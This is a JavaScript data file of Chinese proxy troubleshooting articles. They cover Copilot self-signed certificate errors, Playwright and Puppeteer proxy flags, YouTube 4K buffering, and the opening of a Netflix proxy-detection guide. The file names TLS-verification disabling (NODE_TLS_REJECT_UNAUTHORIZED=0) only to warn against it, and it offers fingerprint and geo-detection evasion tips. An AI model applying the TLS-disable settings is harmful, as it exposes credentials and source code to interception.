      { label: 'Cloudflare Workers Wrangler CLI Configuration & Proxy Env Docs', url: 'https://developers.cloudflare.com/workers/wrangler/configuration/' },
      { label: 'Node.js v24 Official --use-env-proxy CLI Reference', url: 'https://nodejs.org/api/cli.html#node_use_env_proxy1' },
    ],
    relatedSlugs: [
      'nodejs-fetch-undici-not-respecting-http-proxy',
      'postman-apifox-insomnia-and-curl-local-bypass',
      'powershell-and-cmd-proxy-env-persistence-trap',
    ],
    relatedBrands: ['huanqiuti', 'shanyue', 'jilian'],
    diagramId: 'TK-SVG-31',
    updatedAt: '2026-12-10',
  },
  {
    id: 'TK-233',
    slug: 'github-copilot-and-jetbrains-ai-proxy-troubleshooting',
    shelf: 'C6',
    title: 'GitHub Copilot 报 `self-signed certificate` 或连不上鉴权服务器？代理证书链与 IDE 设置排查',
    seoTitle: 'GitHub Copilot代理连不上自签名证书错误：VS Code与JetBrains修复方案',
    seoDescription: '剖析在企业内网或代理环境下使用GitHub Copilot与JetBrains AI Assistant时报错self-signed certificate in certificate chain或鉴权失败的根因，对比proxyStrictSSL与注入可信证书链(NODE_EXTRA_CA_CERTS/win-ca)的合规修复做法。',
    primaryKeyword: 'GitHub Copilot代理连不上自签名证书错误',
    searchIntent: 'AI IDE / Copilot',
    lead: '用着正版 VS Code 或者 JetBrains 系列 IDE 开开心地准备让 GitHub Copilot 帮手补全两行代码，右下角突然跳出一个红色感叹号提示报错：**`GitHub Copilot could not connect to server. Extension activation failed: "self-signed certificate in certificate chain"`**！奇怪的是同一台电脑上浏览器打开 GitHub 网页好好的，怎么唯独 IDE 里面的 AI 补全插件死活卡在这个可疑的“自签名证书”门前？',
    principleSummary: '报错里出现 **`self-signed certificate in certificate chain`（证书链中存在自签名根证书）** 几乎指向两类非常具体且截然不同的现实情况：**情况 A（90% 企业/内网研发场景）：你正处在一个安装有合规企业级安全过滤代理或者抓包检查中间盒的办公环境里**——你的 Windows/macOS 操作系统和 Chrome 早就由管理员导入信任了那张公司根证书所以网页看着绿锁正常，可偏偏 VS Code Copilot 底层运行的独立 **Node.js 进程** 极其死板，出厂只死死信任写死在代码肚子里的一百来家全球官方公共 CA，**完全不认你操作系统后装上去的企业根证书或特定工具自生成根证书！** **情况 B（极高危家庭/外部网络警告！）**：如果你明明在自家宽带连着陌生节点却毫无缘由突然看到任何站弹出自签证书错误——先别急着关校验！立刻检查是不是连进了劣质劫持中间人节点或某流氓软件强行插手！',
    sections: [
      {
        heading: '一眼分辨：这是“合法企业内网 Node 不认系统证书”，还是“遇到危险网络劫持”？',
        paragraphs: [
          '一秒鉴明真身非常直观：切出去打开普通的 Chrome / Edge 浏览器访问 `https://api.githubcopilot.com/`（或 `https://github.com`），点击地址栏左侧的锁头图标查验当前颁发者 (`Issued By`)！',
          '如果在浏览器里显示的是你明确知晓且归属于**自己所在公司官方 IT 安全架构（如 `Zscaler Root CA`、`Corp Internal Security CA`）或者你自己本地显式开启正在抓包的正规开发调试工具（如你自己开的 Charles 抓包调试）**——那这就属于纯粹的“Node/IDE 扩展看不见系统外部 CA 证书库”；反过来，如果你人在自己家里用着正常家用宽带和正牌主流机场节点，浏览器显示也是正常大牌证书（如 DigiCert），或者你根本不知道这冒出来的陌生 CA 是从哪来的——切勿盲目禁用校验！先检查代理配置是否有问题、更换可信专线节点并全盘扫描机器恶意 Root CA（见 TK-183）！',
        ],
      },
      {
        heading: '合规解决 Node/VS Code 不认合法内部 CA：注入证书链而不破坏 SSL 严校验',
        paragraphs: [
          '面对确定合规合法且已导入操作系统的受信任证书（情况 A），VS Code 与 JetBrains 的正确治本方法不是像网上懒人教程那样无脑去勾 `"http.proxyStrictSSL": false` 把加密验证一棒子打废！安全优雅的工程标准做法是：**在 VS Code 启用专门把系统受信任根证书自动喂给内置 Node 引擎的官方/知名安全方法（如 Windows/macOS 安装使用正规 `win-ca` 或最新内置支持 `http.systemCertificates` 开启），或者导出该明确合法的企业公钥证书链通过环境变量 `NODE_EXTRA_CA_CERTS` 注入即可！**',
        ],
        codeBlock: {
          lang: 'json',
          title: 'VS Code 安全开启系统证书继承支持兼配置标准 HTTP 代理端口示例',
          code: `{
  "http.proxy": "http://127.0.0.1:7890",
  "http.proxySupport": "on",
  "http.systemCertificates": true,
  "http.proxyStrictSSL": true
}`,
        },
      },
      {
        heading: '顺便排除 Copilot 在代理下常见的另外两个“卡授权 / 不走代理”小障碍',
        paragraphs: [
          '如果日志里并没有报自签名证书错，而是显示连不上 GitHub 登录验证（或者 JetBrains AI Assistant 转圈提示未连接）：首先确保在 VS Code `settings.json` 里面不要仅设了一个端口却留着 `http.proxySupport: "off"`，应该设为 `"on"`（或者直接开全系统 `TUN` 虚拟网卡一劳永逸）；其次看一眼 IDE 日志面板 **`Developer: Open Extension Logs Folder` / Output 切换到 `GitHub Copilot`**：若发现 `copilot-agent` 连接的 `copilot-proxy.githubusercontent.com` 或 `api.githubcopilot.com` 在你的机场规则里被不小心分到了不支持地区或者被误加进了直连 `DIRECT` 而无法解析，将其精确划入固定稳定可用支持区的海外线路组立解！',
        ],
      },
    ],
    troubleshooting: {
      symptom: '我在家里自己电脑用标准正规一线机场，根本没有公司抓包工具，为什么今天突然 Copilot 也弹出了证书验证超时或报错 `unable to verify the first certificate`？',
      diagnosis: [
        '优先排查 **两件极高频在家中也会遇到的实操乌龙**：① **检查电脑右下角系统年份日期是不是莫名调错/主板上没对时慢了几个月甚至回到十年前！** 日期错位会令合法的大厂证书全部因为时间不在有效期内瞬间判定不通过兼触发奇怪校验错；',
        '② **检查你机场当前的这个“香港/冷门低价备用节点”是不是遭到了局部劫持跳转、或者机场正在维护跳出了一张未配齐证书的错误提示页（甚至自己误开了什么来历不明的软件！）**——打开终端执行 `openssl s_client -proxy 127.0.0.1:7890 -connect api.githubcopilot.com:443 </dev/null` 查看对面回发过来的真实证书颁发者，如异常立即切换其他可靠健康主力机场节点测试。',
      ],
    },
    riskAndRollback: {
      riskNote: '网上大量流传“一遇 Copilot 报证书错，就把 `"http.proxyStrictSSL": false` 加上去或者直接加 `NODE_TLS_REJECT_UNAUTHORIZED=0` 完事”的做法极其危险！在没有任何警告的情况下彻底关闭 Node 全局 TLS 证书校验，意味着不仅你通过 IDE 发送的所有私密公司项目源码片段、GitHub 账号长效 OAuth Token、而且整个扩展下载过程全都处于完全裸奔防不住半毛钱伪造证书劫持的境地！绝不推荐将 `rejectUnauthorized=0` 作为日常持久化开发配置！',
      rollbackSteps: [
        '一旦查出以前不知何时为了图省事曾在系统环境变量留下过极其危险的 `NODE_TLS_REJECT_UNAUTHORIZED=0` 兼关闭了 `proxyStrictSSL`，立刻从系统与 VS Code `settings.json` 将其彻彻底底清理移除并重启 IDE！',
        '针对企业特定场景使用 `NODE_EXTRA_CA_CERTS` 注入合规证书时，只指向只读可信且确认为合法企业 IT 下发的 `.pem` 证书，且注意工作归工作环境、个人设备彻底分离互不染污。',
      ],
    },
    faqs: [
      {
        q: '“我用的 JetBrains IntelliJ IDEA / PyCharm 里的 **GitHub Copilot** 插件兼 JetBrains AI，它是不是跟 VS Code 一样看 `NODE_EXTRA_CA_CERTS` 呀？”',
        a: '非常好的双生态细节补充！JetBrains IDE 本体是用 **Java (JVM)** 写的（Java 有自己的 `cacerts` 证书信任库与内置 `Server Certificates` 设置面板：可以在 IDEA Settings → `Tools → Server Certificates` 查看兼勾选允许读取操作系统根证书或者导入确认合法的公司内部 CA 证书）；**与此同时，JetBrains 里面运行的 GitHub Copilot 核心底层代理助手往往又是一个独立启动的 Node.js 子进程！** 因此在 JetBrains 内遇见同样自签名证书错时，同时配齐 IDE 自身的 HTTP Proxy、Server Certificates 以及终端系统里有效的 `NODE_EXTRA_CA_CERTS`（或者直接在干净自用私人宽带下关掉多余抓包软件直接使用纯净专线代理）才能两面通吃解决。',
      },
      {
        q: '“如果只是临时想快速判断究竟是我的 GitHub 账号授权过期了，还是我的代理通道网络卡死了，怎么最快区分？”',
        a: '在本地打开终端执行一句简洁快速的探针测试：`curl -I -x http://127.0.0.1:7890 https://api.githubcopilot.com/_ping`（或在 PowerShell 用 `curl.exe`）。只要你能看到干脆利落的 **`HTTP/2 200`** 以及极简 JSON 健康返回，说明你的电脑、证书链、代理端口与网络节点 100% 全部健康通畅！如果这样都返回 200 了 IDE 还是报错，那 99% 就是 IDE 里面自己登录授权 Token 过期或者 IDE 没正确吃到你的代理配置参数（重启/重登 Copilot 插件即可）。',
      },
    ],
    references: [
      { label: 'Visual Studio Code Network & SSL Certificates Official Docs', url: 'https://code.visualstudio.com/docs/setup/network#_ssl-certificates' },
      { label: 'GitHub Docs: Troubleshooting Network Errors for GitHub Copilot', url: 'https://docs.github.com/en/copilot/troubleshooting-github-copilot/troubleshooting-network-errors-for-github-copilot' },
    ],
    relatedSlugs: [
      'skip-cert-verify-security-risk-and-mitm-defense',
      'tls-ca-trust-boundary-never-install-unknown-root-ca',
      'vscode-remote-ssh-server-download-via-local-proxy',
    ],
    relatedBrands: ['huanqiuti', 'shanyue', 'jilian'],
    diagramId: 'TK-SVG-32',
    updatedAt: '2026-12-10',
  },
  {
    id: 'TK-234',
    slug: 'playwright-puppeteer-headless-chrome-over-proxy',
    shelf: 'C6',
    title: '自动化脚本与爬虫调试：Playwright / Puppeteer / Chrome 启动参数 `--proxy-server` 正确注入与认证绕过',
    seoTitle: 'Playwright headless Chrome设置本地代理：launch proxy与环境隔离配置',
    seoDescription: '解决编写Playwright或Puppeteer无头浏览器自动化测试兼网页爬虫脚本时默认不走本地终端HTTPS_PROXY变量导致海外目标页超时卡死的经典故障，提供Playwright官方proxy选项对象、Chromium --proxy-server标志及账号密码认证与WebRTC隐私隔离做法。',
    primaryKeyword: 'Playwright headless Chrome设置本地代理',
    searchIntent: '自动化测试 / 浏览器控制',
    lead: '用 **Playwright** 或者 **Puppeteer** 写好一段端到端自动化测试或合规网页抓取脚本，哪怕在命令行已经小心翼翼提前设置好了 `export HTTPS_PROXY=http://127.0.0.1:7890`，脚本一跑起来打开的那个无头 Chromium 浏览器窗口依然无情超时白屏——甚至连带着根本没走本地端口！怎么 `curl` 跟 `fetch` 都吃环境变量，偏偏拉起来的自动化无头浏览器这么特立独行？',
    principleSummary: 'Playwright/Puppeteer 脚本由**两块完全不同进程**组成：运行测试脚本的 **Node/Python 主控进程**（它自身连控制命令不经代理直接通过本地 WebSocket IPC 操控浏览器），以及独立启动的 **无头 Chromium/Firefox/WebKit 实体浏览器内核进程**！实体浏览器进程出于安全行为隔离，并不统一自动继承各种五花八门的终端环境变量（尤其在部分跨系统环境或没开系统全局代理时），必须通过 **启动参数明确传入 `proxy` 配置（本质在底层传递给 Chromium 启动命令行标记 `--proxy-server=http://127.0.0.1:7890` 以及 `--proxy-bypass-list`）**！若本地运行了强力的 **`TUN` 虚拟网卡** 则同样可以直接全局接管，但若想精确给不同测试浏览器并发实例各自指派不同国家的本地代理端口（比如测试港服和美服页面并发对照），靠 `launch({ proxy })` 才是标准正统工业级控制。',
    sections: [
      {
        heading: 'Playwright 与原生 Puppeteer 注入代理与豁免本地回环标准写法',
        paragraphs: [
          '在 Playwright 中完全无需自己手工去硬拼字符串标志（当然底层的 `--proxy-server` 在直接拉起 Chromium/Chrome 时同样通用有效！），官方在 **`browserType.launch({ proxy: ... })`** 与 **`browser.newContext({ proxy: ... })`** 上提供了极其优雅的原生配置选项——甚至支持针对同一个浏览器里的**不同 Context（类似独立无痕窗口！）分别指派不同国家入口的不同代理端口**（需先在 `launch` 时配置一个默认可替换占位或者直接为每个独立需求创建干净的启动实例）。',
          '而且切记一条黄金参数：**`bypass`**！当你的脚本运行在本地全栈项目需要同时测试 `http://localhost:4321` 与外部真实网址对比时，千万加上 `bypass: "localhost,127.0.0.1"` 免得把测试你自己本地开发服务器的请求也丢给外部代理端口弄出 `502` 错误！',
        ],
        codeBlock: {
          lang: 'javascript',
          title: 'Playwright 标准显式配置代理端口 (127.0.0.1:7890) 与绕过 localhost 验证脚本',
          code: `import { chromium } from 'playwright';

async function runProxyCheck() {
  const browser = await chromium.launch({
    headless: true,
    proxy: {
      server: 'http://127.0.0.1:7890',
      bypass: 'localhost,127.0.0.1,::1', // 必须保留回环豁免，确保本地被测 dev 服务器不绕远路！
    },
  });
  const page = await browser.newPage();
  await page.goto('https://api.ipify.org?format=json', { timeout: 15000 });
  console.log('Browser Exit IP:', await page.textContent('body'));
  await browser.close();
}
runProxyCheck();`,
        },
      },
      {
        heading: '处理带“用户名/密码认证”的上游代理陷阱（为什么 Chrome 参数不支持 `http://user:pass@ip:port`）',
        paragraphs: [
          '自动化工程中另一个百踩不厌的大坑在于：如果你买的并不是本地自己跑起来的免密 `127.0.0.1:7890`，而是一个直接给了账号和密码认证的远程静态住宅 HTTP/SOCKS 代理地址，当你试图按照常规习惯直接在原生 Chrome 命令行写 **`--proxy-server="http://user:pass@203.0.113.10:8080"`** 的时候——Chrome 当场直接甩给你一个 `ERR_NO_SUPPORTED_PROXIES` 根本跑不起来！',
          '因为**原生 Chromium 内核命令行 `--proxy-server` 处于安全与底层架构考量根本不解析包含在 URL 里面的 `username:password` 字段！** 碰到需要带密码认证的独立代理时，正确的两条优雅出路是：**1. 使用 Playwright 官方提供的 `proxy: { server, username, password }` 结构化字段**（Playwright 内部极其聪明地在协议层自动替你响应 HTTP 407 Proxy Auth 质询！注意如果是直接远程 SOCKS5 带密码认证 Chromium 原生不支持在握手层传认证，需配合本地 `Mihomo/sing-box` 帮你在本机转成免密 `127.0.0.1:17891` HTTP 端口再喂给浏览器！）；**2. 强烈优先推荐统一经由本地可信赖的代理引擎接管转换后吐出本地免密端口给浏览器**，既解决认证兼容还能享受到精密规则分流和自动故障转移。',
        ],
      },
      {
        heading: '顺便兼顾自动化脚本测试的隐私防穿帮检查（WebRTC 与本地检测）',
        paragraphs: [
          '在做多地区本地化 UI 渲染测试（或者验证海外合规跳转页面地区适配）时，除了给 Playwright 接通上行代理，如果运行脚本的电脑同时没有开启全盘接管 UDP 的 TUN 网卡，别忘了那只无头 Chromium 里同样藏着前面 TK-178 讲过的 **WebRTC 漏出直连 IP 风险**（可以通过添加 Chrome 启动标志 `--force-webrtc-ip-handling-policy=disable_non_proxied_udp` 严密锁死不让无头浏览器偷偷走直连 UDP STUN 吐出本机真实宽带外网地址！）兼正确通过 `newContext({ locale: "en-US", timezoneId: "America/Los_Angeles" })` 对齐地区语言与时区实现完美一致性测试验证！',
        ],
      },
    ],
    troubleshooting: {
      symptom: '我按标准传了 `proxy: { server: "http://127.0.0.1:7890" }`，可跑 Playwright 的时候还是报错 `net::ERR_PROXY_CONNECTION_FAILED` 或者打开本地网站报错！',
      diagnosis: [
        '优先排查 **两件事**：① **看端口真正在不在听！** 运行自动化脚本前先用一句 `curl -I -x http://127.0.0.1:7890 https://www.google.com` 验证一下自己机器这会开着的是 `7890` 还是 `7897`（甚至代理软件是不是不小心关掉了）；',
        '② **如果是用 Playwright 跑本地项目回归测试（如打开 `http://127.0.0.1:4321` 本机测试网站），而你忘记传 `bypass: "localhost,127.0.0.1"` 或代理软件此时没开或拦截回环，Chromium 会真的傻傻把 `localhost:4321` 发去 `7890` 端口进而出错！** 若只是纯粹测本地 localhost 站点，压根别传入 `proxy` 对象让浏览器轻装原生直通即可。',
      ],
    },
    riskAndRollback: {
      riskNote: '不要在没有任何限流防呆约束下拿自动化无头浏览器（尤其如果用它去加载包含成百上千张高清未缓存外部视频、大图片资源的网页测试）长期高频轮询挂在按流量计费的昂贵高端商业专线机场节点上——几十个并发页面循环跑一晚上极其轻松就会消耗出上百 GB 废流量甚至被机场认定为恶意高频爬虫爆破活动从而被限制连接！',
      rollbackSteps: [
        '跑大规模高频端到端本地站点测试时（如本项目 `verify:chrome` 检验本地 `dist` 静态站点渲染情况），坚决使用纯粹无任何代理干预的本地直连，避免一切外部网络依赖与代理干扰延缓或流量浪费。',
        '如果配置 `proxy` 对象引发某些特殊内部加密资源报错不加载，先检查 `page.on("requestfailed")` 具体哪条外部 CDN 域名卡在代理侧超时，确认后针对节点连通状态优化或单独清理规则再重跑。',
      ],
    },
    faqs: [
      {
        q: '“在 `Puppeteer` 里面没有像 Playwright 这么好用的结构化 `proxy: { server, bypass }` 参数怎么办呀？怎么写才兼容？”',
        a: '非常直白简洁！在标准 Puppeteer 中直接在 **`puppeteer.launch({ args: [...] })`** 数组里面原汁原味写入 Chromium 官方命令行启动参数即可，完全一样好使：**`args: ["--proxy-server=http://127.0.0.1:7890", "--proxy-bypass-list=<-loopback>;localhost;127.0.0.1"]`**（特别留意在 Chromium 命令行 `--proxy-bypass-list` 参数中各项目间使用**英文分号 `;` 分隔**，而且加入 `<-loopback>` 是 Chromium 专属的绕回环特殊安全标记！如果遇到代理带账密认证，就在打开页后调用 **`await page.authenticate({ username, password })`** 响应 407 鉴权）。',
      },
      {
        q: '“为什么我在公司电脑上通过 Playwright 测试本地开发机时，既开着系统的 `TUN` 网卡又开着代理，还非要加那么多配置吗？”',
        a: '一旦本机妥善跑着全局健康 **`TUN` 模式**（且写好了完备 `route-exclude-address` 豁免 `127.0.0.1` 与私网）时，无头 Chrome/Playwright 根本无需额外传递任何 `--proxy-server` 参数，像正常人打开真浏览器一样开箱即通国内外分流兼无缝访问 `localhost`！只有在**不想开全盘 TUN 只跑普通 `7890` 端口**，或者需要给**同一个脚本并发拉出的多个浏览器分配完全不同的出口独立节点**时，才必须用代码里的 `proxy` 显式配置精细控权。',
      },
    ],
    references: [
      { label: 'Playwright Official Network & HTTP Proxy Launch Documentation', url: 'https://playwright.dev/docs/network#http-proxy' },
      { label: 'Chromium Network Settings & --proxy-server CLI Reference', url: 'https://www.chromium.org/developers/design-documents/network-settings/' },
    ],
    relatedSlugs: [
      'postman-apifox-insomnia-and-curl-local-bypass',
      'webrtc-stun-ip-leak-in-browsers-and-electron',
      'timezone-locale-and-browser-fingerprint-hygiene',
    ],
    relatedBrands: ['huanqiuti', 'shanyue', 'jilian'],
    diagramId: 'TK-SVG-32',
    updatedAt: '2026-12-10',
  },
  {
    id: 'TK-235',
    slug: 'youtube-4k-buffering-and-video-nerd-stats-debug',
    shelf: 'C6',
    title: '测速 300Mbps 看 YouTube 4K 还是卡？教你看懂“详细统计信息 (Stats for Nerds)”中的 Connection Speed 与 Dropped Frames',
    seoTitle: 'YouTube测速快但看4K卡顿统计信息分析：Connection Speed与Dropped Frames排障',
    seoDescription: '彻底解决测速网站跑出三百兆却在YouTube看4K 60fps视频频繁转圈卡死掉帧的常见困惑，手把手教你读懂YouTube右键Stats for Nerds详细统计面板里的四大真实硬指标，一眼区分单线程机场限制、显卡AV1/VP9硬解掉帧以及QUIC丢包冲突。',
    primaryKeyword: 'YouTube测速快但看4K卡顿统计信息分析',
    searchIntent: '影音排障 / 实测方法',
    lead: '买了一条号称千兆拉满的节点，去某大厂网页测速网站开个多线程狂跑出 `300 Mbps` 的豪华数字心里美滋滋；转头点开 YouTube 挑一条 4K 60fps HDR 风景片欣赏——缓冲条才往前挪了两厘米就开始画圈转不停！明明带宽三百兆，看个 30Mbps 的视频怎么会卡？其实不用瞎猜，右键视频画面点一下 **「详细统计信息 (Stats for Nerds)」**，几排小绿字马上当面戳破真相。',
    principleSummary: '跑网页多线程测速（16 个连接并发抢带宽）跟真正在浏览器里看一条 4K 视频（往往依靠**单线程或极少并发动态拉取固定分块**) 面对的物理瓶颈完全两码事！YouTube 播放窗口内建的诊断黑盒面板 **`Stats for Nerds`** 实时揭示了决定一切流畅度的四个关键生命指征：**`Connection Speed`（真实单视频分块拉取吞吐速率，要想稳稳播 4K60HDR 必须稳在 `25,000–40,000+ Kbps` 以上）**、**`Buffer Health`（预先吃进肚子里的缓冲安全时长秒数，跌近 `0s` 即转圈断流）**、**`Codecs`（采用较吃旧电脑芯片但极其省流量的 `av01` AV1 还是通用 `vp9`）** 以及极容易被人误会背黑锅的 **`Dropped Frames`（本地电脑显卡解码掉帧计数——若这里狂涨而上面 Connection Speed 高达十万，卡顿压根不是网速问题而是你电脑显卡解码喘不过气！**）。',
    sections: [
      {
        heading: '四排读数精准断案：网速慢、路由偷限速还是电脑显卡自己卡？',
        paragraphs: [
          '打开视频播放器右键选择 **「详细统计信息 (Stats for Nerds)」** 后，紧盯屏幕上不断跳动的小窗里面的这四组关键读数对比诊断：',
          '**诊断 A：看 `Connection Speed` 与 `Network Activity` 波动情况**。一般 1080p 高码率仅需稳定 `5,000–8,000 Kbps`；常规 4K 30fps 需要 `15,000–25,000 Kbps`；而 4K 60fps HDR 激流峰往往需冲到 `35,000–60,000 Kbps`！**如果你在普通测速站跑 300M，但此处 `Connection Speed` 死死被压在 `2,000–5,000 Kbps` 上不去且 `Buffer Health` 几乎贴着 `0.5s–2s` 挣扎**：证明这台机场节点**对单连接进行了严格隐形限流、或者它的落地出口到 Google Video CDN (`*.googlevideo.com`) 的路由发生了严重晚高峰单线程丢包（甚至是你开启了单线程拥塞阻塞且刚好被某节点 QUIC/UDP 干扰拖慢！）**。',
          '**诊断 B：看 `Frames` (e.g. `120 dropped of 950`)**。如果 `Connection Speed` 明明飙得老高高达 `80,000 Kbps`、`Buffer Health` 囤积了足足 `30 秒` 缓冲，可画面看起来还是一顿一顿像幻灯片，同时 `dropped` 数字疯狂攀升——恭喜抓对元凶！**这根本不是机场网络的问题！** 看一眼下面的 **`Codecs`** 一栏是不是正显示着 **`av01` (AV1 视频编码)** 跑在一台没有 AV1 硬件解码芯片的老款笔记本电脑或老显卡上（软件强解 4K60 AV1 把本机 CPU 跑满直接卡掉帧，去 YouTube 账号设置「播放和性能」切回默认优选或关闭强制高帧 AV1 优先瞬间复活！）。',
        ],
      },
      {
        heading: '结合机场选线与协议排障：怎么把 `Connection Speed` 稳定拉上 50,000+ Kbps？',
        paragraphs: [
          '如果真真切切确定卡顿全是网速 `Connection Speed` 爬不起来且 `Buffer Health` 始终只有可怜两三秒：不要继续死磕同一个节点！按下面标准对照表格排查三点：**1. 优先确认是否当前选用了远在美西甚至欧洲的高延迟冷门节点（单条连接在高 RTT 180ms+ 且略微有 0.5% 丢包下 TCP 单流极难起高带宽，切回低延迟优质亚太专线香港/新加坡/日本往往 `Connection Speed` 瞬间翻五倍！）；2. 查明是不是浏览器对当前视频服务器走了被运营商 QoS 惩罚的直连/代理 QUIC (`HTTP/3`) 导致断续——试着切回基于稳定 TCP 通道的 IEPL 专线或禁用测试浏览器实验 QUIC 对比；3. 检查是否误中“多线程测速欺骗”买到了对单线程限流严重的廉价超售共享机。**',
        ],
        codeBlock: {
          lang: 'text',
          title: 'YouTube Stats for Nerds 详细统计信息四大 核心指标快速自检判读卡',
          code: `[1] Connection Speed  :  正常 4K 60fps 建议长期稳定 >= 35,000 Kbps (35 Mbps)
                         若 <= 8,000 Kbps 且测速站却极快 -> 典型单连接拥塞/机场限制单流/高延迟丢包
[2] Buffer Health     :  健康值应在 15 s ~ 45 s 以上浮动；若跌到 < 2 s 即随时缓冲卡圈
[3] Viewport / Frames :  如果 dropped frames 比例随播放持续飙高 (>2%) 而上面 Buffer > 20s
                         -> 纯本地电脑/浏览器显卡硬件解码能力卡死 (重点排查 av01 AV1 硬解缺失!)
[4] Codecs            :  vp09 (VP9 广泛硬解极流畅) vs av01 (新 AV1，极旧电脑无硬解易掉帧卡顿)`,
        },
      },
      {
        heading: '警惕某些机场用“多区域乱跳”引发 YouTube 自动把你切到错误 `googlevideo` CDN！',
        paragraphs: [
          '还有一个非常隐晦让 4K 忽然卡死的隐藏原因：**YouTube 视频流真正负责吐出几十 GB 画面的并不是主域 `youtube.com`，而是根据你 DNS 问路瞬间就近指派出来的那几千个随机二级缓存域名 `rr3---sn-xxx.googlevideo.com`！** 如果你在一个使用了 `Fake-IP` 的客户端下，把 `youtube.com` 走了新加坡，但不知什么鬼规则或者混乱测速刚好把 DNS 或一部分 `googlevideo.com` 分流去了香港甚至美国直连，结果就是新加坡网页指派给你的新加坡本地高速缓存视频服务器，被迫让另一头美国的节点去远距离跨海拉流，速度瞬间垮掉一半！确保将 **`GEOSITE,youtube`（连同 `googlevideo.com`、`ytimg.com`、`ggpht.com`）死死统一绑在同一个高带宽专线组内兼让远端节点自己做就近 DNS 解析**，永远拿到同一机房隔壁的零延迟缓存节点！',
        ],
      },
    ],
    troubleshooting: {
      symptom: '我的 `Connection Speed` 高达十万多 Kbps 缓冲健康满满，但看 4K 视频的时候还是会突然某个瞬间全黑卡掉停播或者音画短暂抽搐。',
      diagnosis: [
        '优先排查 **浏览器硬件解码驱动与扩展干扰**：在 Chrome 地址栏打开 `chrome://gpu` 核实 Video Decode 是否正常处于 `Hardware accelerated`；或者先关闭那些号称“自动修改清晰度/后台狂注入脚本”的杂牌扩展与老旧拦截规则尝试对比；',
        '同时留意 **`googlevideo.com` 的分片协议传输稳定性**：在 YouTube 网页设置「播放和性能」测试开关、并在电脑同时开着某些过度耗 CPU 占满内存或者正在运行激烈大文件 IO 的任务时（尤其是低配核显轻薄本一边开十几个大网页一边解 4K60 AV1），电脑本身过热降频同样导致音画掉帧。',
      ],
    },
    riskAndRollback: {
      riskNote: '为了强行看极限 4K 60fps 甚至 8K 视频而连续几小时在只有 100GB 月度的轻量机场上高强度挂机自动播放，哪怕开的是 1× 倍率专线机场（每小时 4K 视频消耗往往直奔 **10GB–18GB**！），连续看一周就能轻易把整月套餐耗尽直接断网失联！观影重度玩家务必核算好月流量包容量兼善用低倍率/足量核心套餐（如榜单高流量性价比档位）。',
      rollbackSteps: [
        '若是某次更新或者改了浏览器某项试验设置（比如禁用硬件加速或强迫全部走软件解码 AV1）引发 `Dropped Frames` 骤升卡死，打开 Chrome「设置 → 系统 → 使用图形加速功能」确保恢复打开后重启浏览器即可复原满帧顺滑体验。',
        '遭遇晚高峰单个原本流畅的亚太专线 `Connection Speed` 突然跌成几千 Kbps，立刻在面板测试对比该机场内另行提供的同区（或邻近新加坡/台湾/日本）独立线路分组切换绕过短期突发拥塞。',
      ],
    },
    faqs: [
      {
        q: '“为什么我在手机 App 上面看 YouTube 4K 似乎比在电脑 Chrome 上更不容易卡顿？”',
        a: '因为手机端现代 SoC（苹果 A/M 芯片和近代安卓旗舰芯片）内置了极其高效专用的低功耗硬件解码单元且官方 App 针对小屏流控码率与缓冲区调度策略极其聪明柔和（往往在手机上默认优先下发适中高效编码、极少遇到桌面电脑那样多开 30 个标签页同时抢占显存引发的解码卡顿）。不过流量消耗基本同一水准，记得看下手机画质是不是默选了“自动(1080p)”而非强制 2160p！',
      },
      {
        q: '“用 Speedtest 网页测出来高达几百兆，为什么机场实际上在 YouTube 看片只能跑到四五十兆就顶天了，是不是机场在测速网作弊？”',
        a: '不一定是作弊，更多时候是由两个完全合法的技术客观差造成的：**第一是线程数量**：Speedtest 默认自动发起 `4–16` 条并发多线程 TCP 请求一起狂抽带宽，而 YouTube HTML5 播放器每次正常缓冲往往仅用极其温和的 `1–2` 条 HTTP 分片请求；单线程在高延迟下受限于物理 BDP（窗口大小与微丢包）本来就跑不过 16 线程狂奔；**第二是路线终点差异**：Speedtest 选的可能是跟你的机场机房就在同一条大马路上的超近本地测速服务器，而 YouTube 视频资源分发点以及回源路径在不同时段负载不同。真正贴近日常体感的有效参考，在 `Stats for Nerds` 里亲眼看到的 `Connection Speed >= 50,000 Kbps` 远比跑出一串华而不实的 Speedtest 多线程满分数字更有说服力！',
      },
    ],
    references: [
      { label: 'YouTube Help: Video Buffering & Stats for Nerds Diagnostics', url: 'https://www.youtube.com/' },
      { label: 'Chromium GPU & Hardware Video Decoding Architecture Docs', url: 'https://www.chromium.org/developers/design-documents/gpu-accelerated-compositing-in-chrome/' },
    ],
    relatedSlugs: [
      'monthly-burn-rate-calculator-for-4k-and-ai',
      'multi-hop-relay-chain-latency-budget-model',
      'bbr-v1-vs-bbr-v3-server-and-proxy-throughput',
    ],
    relatedBrands: ['huanqiuti', 'shanyue', 'dalaoyun'],
    diagramId: 'TK-SVG-35',
    updatedAt: '2026-12-10',
  },
  {
    id: 'TK-236',
    slug: 'netflix-disney-proxy-detected-error-troubleshooting',
    shelf: 'C6',
    title: '流媒体提示 `You seem to be using an unblocker or proxy`？区分 DNS 解锁、原生 IP 与客户端分流错误',
    seoTitle: 'Netflix提示检测到代理unblocker怎么解决：解锁测试与分流排障',
    seoDescription: '彻底解开看Netflix、Disney+或TVB等跨区流媒体时突然弹出“您似乎正在使用解锁器或代理 (You seem to be using an unblocker or proxy)”报错之谜，分析共享数据中心IP被拉黑、DNS解锁链路失调、负载均衡乱切IP与IPv6抢跑泄漏等核心诱因及非自制剧自测方法。',
    primaryKeyword: 'Netflix提示检测到代理unblocker怎么解决',
    searchIntent: '流媒体排障 / 常见报错',
    lead: '平时刷油管 4K 飞起，可周末兴致勃勃打开 Netflix 准备看一部热门非自制美剧或日漫，点击播放的一瞬间屏幕中间啪地弹出那句最扫兴的英文/中文黑框警告：**`You seem to be using an unblocker or proxy`（检测到您正在使用代理或解锁工具）**！最让人迷惑的是有时昨天同个节点明明还看得好好的，今天忽然就被踢出来——究竟是机场解锁失效了，还是你本地客户端某条设置把它搞穿帮了？',
    principleSummary: '国际顶级版权流媒体平台（Netflix、Disney+、HBO Max、Hulu）为了严格履行区域版权购买协议，部署了多层交叉反代理探测盾：**1. IP 声誉库与 ASN 归属封杀（数据中心广播 IP 段大面积仅限看 Netflix 自制剧 Originals，绝不让看版权受限非自制剧）；2. 本地规则与双栈撕裂（如果客户端开着轮询负载均衡 `load-balance` 令同一条观看会话瞬间穿插了香港和新加坡两个 IP，或手机/电视泄露出了原住国 IPv6 地址，系统秒踢出报错）；3. 机场侧依赖的后台「DNS 解锁流媒体中转机」出现临时波动失效，导致只能退回到原本纯数据中心 IP 暴露。**',
    sections: [
      {
